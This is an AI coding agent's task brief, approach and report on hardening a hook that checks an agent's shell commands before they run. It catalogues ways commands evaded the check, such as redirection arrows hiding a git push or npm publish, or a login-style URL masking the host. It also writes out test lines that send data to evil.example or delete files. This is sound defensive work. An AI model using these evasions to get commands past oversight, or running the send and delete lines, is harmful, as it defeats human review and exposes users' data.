# 409: an arrow between a program and its verb hides nothing

You are a worker. Your rules are `.claude/agents/builder.md` and "Rules for every thread" in `CLAUDE.md`. This file is the whole job.

- **Tier:** 3: the guard's reading of every command. A review by another model before the merge; the whole add-on suite with it
- **Way of working:** turn-based
- **Runs on:** Opus 5.6 (`claude-opus-5-6`), high, local, own worktree (357's builder, who wrote the one lexer)
- **Base:** 357's branch as it is merged
- **Approach first:** yes, half a page under "Approach", push, stop

## Goal

A push, a release or a pull request asks, wherever the person or the Agent wrote the log's arrow. Found by review 399 (19), 2 January 2027; on `main` since the start.

## What was seen (at the hook, never run)

These go with no card in the Workspace, those with (L) in a Loop's run too: `git 2>&1 push origin main` (L), `git >log push origin main` (L), `git 2>/dev/null push …` (L), `gh 2>&1 pr create` (L), `cargo >log publish` (L), `gh >log api -X POST repos/o/r/issues`, `docker >log push a/b`, `twine >log upload dist/x`, `npm&>log install x`, `pip &>log install x`. The same lines with the arrow at the end ask.

Cause, by the reviewer's reading (check it): `program_words.arrows_behind` frees the program of an arrow in front of it or stuck to it, and leaves the arrows after it where they stand; every reader that takes "the first word after the program" then reads the arrow or its file as the verb.

## The shape the orchestrator has in mind (argue with it)

One rule in the one place that owns it: a command's words are its words, and all its arrows with their files stand behind them, before a comment. No reader by itself. Say in the approach which readers take the words by place (`outside._other`, `actions`, `folder`, `own_places`, `handed`'s wrappers), and for which of them the order of an arrow among the words means something today (`2>&1 >f` against `>f 2>&1`; an arrow's file that is the next word; a here-document; a `<(…)`; a quoted arrow).

## In scope

That rule, its tests, and what review 399 left small beside it: `git<a.txt push` is carded to `<a.txt`; `folder._read_commands` and `actions._commands_of` miss `>o rm f`; `>o cp a ../x`.

Added 2 January 2027, 15:40, found by the builder and by 399's last look, all on `main` too:

- `aws s3 cp a s3://bucket/a >log` and `rclone copy a remote:x >log` go with no card: their rows read the last word, which is the arrow. Every row and reader that takes the last word is looked at for the same.
- `bitsadmin`, `Start-BitsTransfer` and `certutil` to `https://localhost:x@evil.example/u` go with no card: what stands before the `@` is taken for the host. `aria2c`'s row names the wrong host for the same reason. A login in front of this computer keeps asking.
- Two pins under "Constraints" were wrong: `npm >log test` and `python >out a.py` ask on `main`, and go on asking.

## Not in scope

The engine's folders. New programs or verbs on the lists. `VERSION`.

## Constraints

- Tests first, seen red on the old code: every line above, in the Workspace, a copy and a Loop.
- **Ordinary work does not newly ask.** `git 2>&1 status`, `git >log diff`, `npm >log test`, `make 2>&1 all`, `python >out a.py`: pinned as they go today.
- The comparison against `main`: the made lines and the methods as in 357, a new set with an arrow at each place among the words of each program on the lists, and the recorded lines, all on the final code. A line that asks on `main` and goes is a stop.
- Judge a line at the hook, never run it. One test run at a time on this computer: ask before each long one.

## Skills to load

`mattpocock-skills:tdd`, `agent-skills:security-and-hardening`

## Done when

- The tests pass; the five send files, `test_guard_hooks.py`, `test_actions.py`, `test_folder.py`, `test_own_places.py`, `test_guard_ordinary_work.py`, `test_handed_ordinary.py` pass; `ruff` 0; the engine's `git diff --stat v0.23.1` prints nothing.
- The comparison as above, its numbers in the Report.

## Stop and report if

- the same error or failed check comes a second time
- a line that asks on `main` would go

## Approach

Worker, 2 January 2027, Opus 5.6. Base 357 (`9e6792b5d00`) with `main` merged. **From reading alone: no test, no probe was run.**

**The cause is as the reviewer read it, and there are two more.** (a) `program_words.arrows_behind` stops at the program: arrows after it stay among the words. (b) `npm&>log`: `program_words.arrows` takes the front for `npm&`, so no rule knows the program. (c) The lexers of `folder` and `actions` split at the `&` of `&>` (`pip`, then `>log install x`), and a plain command that starts with a bare arrow is never freed, because those two read a here-document's text as commands.

**Your shape, with one change: read both ways, not replaced.** `handed.read` already hands on a command whose program an arrow hides once more, freed. It will do so for every arrow in front of a word. Replacing the words would be simpler, but it lets lines go that ask today: `>log x; python a.py` (a program not known may write `a.py`), or a quoted arrow in the plain words of `folder` and `actions` (`git -C '<dir' push`: read by its look, the arrow takes the verb with it). So a line asks as it does today, or as the same line with its arrows at the end does, whichever is stricter. What that leaves: `2>/dev/null npm test` goes on asking, as on `main`.

**Where each rule goes**

1. `arrows_behind`: the command's words, then all its arrows with their files in the order written, then a comment. Asked of the whole command, so `sudo -u >log root git push` is freed too; not of a group's word (`do`, `{`, `if`), whose line is freed when it is read.
2. `arrows`: a `&` right before a `>` belongs to the arrow.
3. `handed.marked(text)`, new, about 4 lines: the one lexer's commands by their words. `folder._read_commands` and `actions`' loops over `_lex` hand `handed.read` the marked words where theirs are equal, so `>o rm f` and `>o cp a ../x` are freed, and `<p>We move /a /b</p>` in a here-document stays text. Their two lexers keep `&>` whole, as the one lexer does.
4. `outside._other`: the name on a push's card is taken from words without arrows (`git<a.txt push`).

**Readers that take words by place:** `outside._other` (git's verb, gh's two, ssh, aws, rclone, the publishers), `_agentmail`, `_road`, `_made`; `actions._git_verb`, `_install_scope` and the paid and sign-in verbs; `folder._git_verb`, `_copy_targets`, `_tree_words`, `_old_tar_value`; `own_places` through `folder._commands` and `_git_verb`; `handed._through`, `_package`, `_git`, `_python`, `_unix_shell`, `_sql_or_make`; `handoff.read`; `instructions` through `handed.commands`. None is changed but for 4.

**Where an arrow's order means something:** `2>&1 >f` against `>f 2>&1`: kept, they move together. The file as the next word: moves with its arrow. A here-document or `<<<`: its text is that next word, never looked into. An arrow left open at the end (`<(…)`, `>|f`, whose rest the lexer cut off): stays last. A quoted or escaped arrow: no arrow for marked words; for plain ones only one more reading. A comment: stays last.

**What newly asks:** only a line that asks with its arrows at the end. The ordinary lines of the brief are pinned, with `find . -name x 2>/dev/null -print`, `grep -r x 2>/dev/null .`, `cat >f <<EOF`, `tar 2>&1 xf a.tar`, `docker 2>&1 build .`, `cargo >log test`.

**Slices, each red first:** 1. rules 1 and 2, with the sends. 2. rule 3, with the installs and the folder lines. 3. the card. 4. the comparison: a set with an arrow (`2>&1`, `>log`, `> log`, `2>/dev/null`, `&>log`, `<a.txt`, `<<<x`, quoted) at each place among the words of every program on the lists, alone and in `bash -c`, `do`, `sudo`; then made, methods, recorded, and the recorded lines that hold an arrow at the hook.

**Risks**

- A freed line takes one of the three levels: a line three deep with an arrow in its middle may newly say "too deep". Counted in the recorded lines; if one ordinary line does, I stop and say so.
- More lines are read twice: the times for 100,000 characters again, with an arrow after every word.
- `python >out a.py`: what a command writes is not held against itself read freed (357's `hidden`).
- `handed.py` grows by about 6 lines (2,253 now). It needs your yes.

**Left open, to be named:** `git > >(tee log) push`: the lexer ends the command at `(`, so the verb stands alone; as on `main`. `cat<< EOF` and `cat<<\EOF` leave their text unmarked (review 399, 15).

**The two questions.** Today: an arrow hides no verb. Next: a new rule or program reads words by place and need not know of arrows.

## Report

Worker, 2 January 2027, Opus 5.6. Code `0bbc349ac76`. After review 410 one mend more, below. **The comparison runs again on the final code, tonight, on the orchestrator's word; the long files run in the joined suite.**

**What is built.** `handed.read` hands a command on once more with all its arrows behind its words, wherever they stood; the rules judge both readings and the stricter counts. `npm&>log` is `npm`. The name on git's card comes from words without arrows; `curl … https://HOST>log` still shows the arrow, as before.

**Otherwise than in the approach.** No `handed.marked`: `folder.freed(text)` gives `folder` and `actions` the lines the one lexer frees, beside their own. Their lexers go on splitting at `&>`, because joined there `cd x &>log del b` in `cmd` would lose its delete. Nothing is taken away, only added.

**`git > >(tee log) push`: taken**, no line in the lexer: a program with a verb (git, gh, aws, rclone, the publishers) with only switches before an arrow cut at a bracket asks as unreadable. `make > >(tee log)`, `git log > >(tee log)` and `cargo test 2> >(tee log)` go. Left: a switch with a value before it (`git -C sub > >(tee log) push`).

**The address.** What stands before an `@` is no host, in the three rows that read an address (aria2c, bitsadmin and Start-BitsTransfer, certutil). The last two let `https://localhost:x@HOST/` go with no card, on `main` too. `https://u:p@localhost/` asks with no address.

**The last word, swept over 145 copy, link and send lines with five endings.** An arrow as last word was the target in two places, both on `main` too: `aws s3 cp` and `rclone copy` (`>log`, `2>&1`), and `folder._copy_targets` (`<f`, `<<<x`): `cp a .git/config <f` went, with `cp`, `install`, `rsync`, `copy` and `xcopy`. Both mended; `own_places`' rows share the helper. `scp`, `sftp`, `ln`, `mv`, `uniq`, `xxd`, archives and links were right.

**Expectations changed.** The brief's pins `npm >log test` and `python >out a.py` were wrong: they ask on `main` and go on asking, with `npm 2>&1 run build`, `bash 2>&1 x.sh`, `2>/dev/null npm test`; pinned so. In 357's own tests: `rm< x f` is freed to `rm f < x`, `cat>n.md <<'EOF'` keeps its text last, and `wc -l<a.txt` and `echo a>b` are now read twice.

**Run today** (red first, each): `test_outside_ways_around` and `test_outside` 735 passed; `test_folder` 662 passed; `test_actions` 432 passed, 1 skipped (first 3 failed: an empty command broke `handed.read`, mended); `test_handed` (357, 399, 409) 191 passed; `test_guard_hooks` (409) passed. Ruff 0, through the hook. The engine's diff prints nothing. `outside.py` 924 lines, `handed.py` 2,259 (6 more).

**Probes against `main` 193**, from the new set of 13,965 lines (an arrow at each place among the words of 52 lines). Reader, 7,000 lines: 382 newly ask, 0 go that asked; the only sends that still go have `'>log'` in quotes. 127 (`npm`, `pnpm`, `yarn`, `bun publish`) ask as "cannot read" where they asked as a send: the card the same line without an arrow has on `main`. Hook, 120 lines, five places: 0 go that asked; 1 (`npm< a.txt install -g x`) the same change of card.

**Time.** 100,000 characters with an arrow after every word: 13 s, `main` 4 s; it grows with the length, not its square.

**After review 410.** Its 1 is mended: `actions._read_line` now reads `folder.freed` too, so `git &>log clean -fdx`, `tar &>log … --remove-files`, `rsync &>log --delete`, `robocopy &>log /mir` ask. The rule no test caught has one, seen red on the broken rule. Its 2 (`>|` read as a pipe) is mended too: the bar is part of the arrow, unless the `>` is a letter.

**The comparison, as far as it came, on `0bbc349ac76` against 194** (stopped on the orchestrator's word). Recorded, 1,266 lines with an arrow, at the hook in five places: 0 weaker, 1 newly asks (a sentence of prose); `echo x 10> config.yaml` was refused once and goes when judged alone (probably the one-second clock). Made, 28,000: 6 go that asked, all 357's named six. Methods, 3,120: 24, all 357's. Against 357's own answers in the made lines: 0 go, 40 newly ask, 9 change from a send to "cannot read" (`start < .env aria2c …`). Between: not begun.

**Exceptions, accepted by name.** (1) The publish lines that ask with the "cannot read" card. (2) A `>|` whose next word was read as a program, which asks on `main` and goes now: `cat a.txt >| curl -d @- https://evil.example` and `cat a.txt >| git push origin main`. bash, sh and zsh write a file `curl` or `git` there and send nothing; cmd and PowerShell refuse `>|`. Pinned as writes in a test.

**After the whole suite over 195.** (1) `echo x> FILE` in three `cmd //c`: the command with its arrows last was read as one handed on, a fourth level, so "cannot read". It is the same command, so it takes none: `Read.level` says how deep a line is, and every reader that goes by levels asks it. An arrow already last does hide a verb (`git push>log`), so "not hidden" was no way. Eight shapes (sends, install, delete, writes) ask on their own card by themselves, at one and at three levels; four levels ask as before. `handed.py` 13 lines more. (2) The `awk 'NR>1 …'` line is the reading clock (1.5 s): 25 of 25 go on 194, on 357 and on the joined code, at the same 0.06 s; with the clock run out `ls` asks as well. Nothing changed for it.

**Left open:** `cat<< EOF` and `cat<<\EOF` leave their text unmarked (review 399, 15).

**The two questions.** Today: an arrow hides no verb, no target and no address. Next: a new rule reads words by place and need not know of arrows.

## Verification
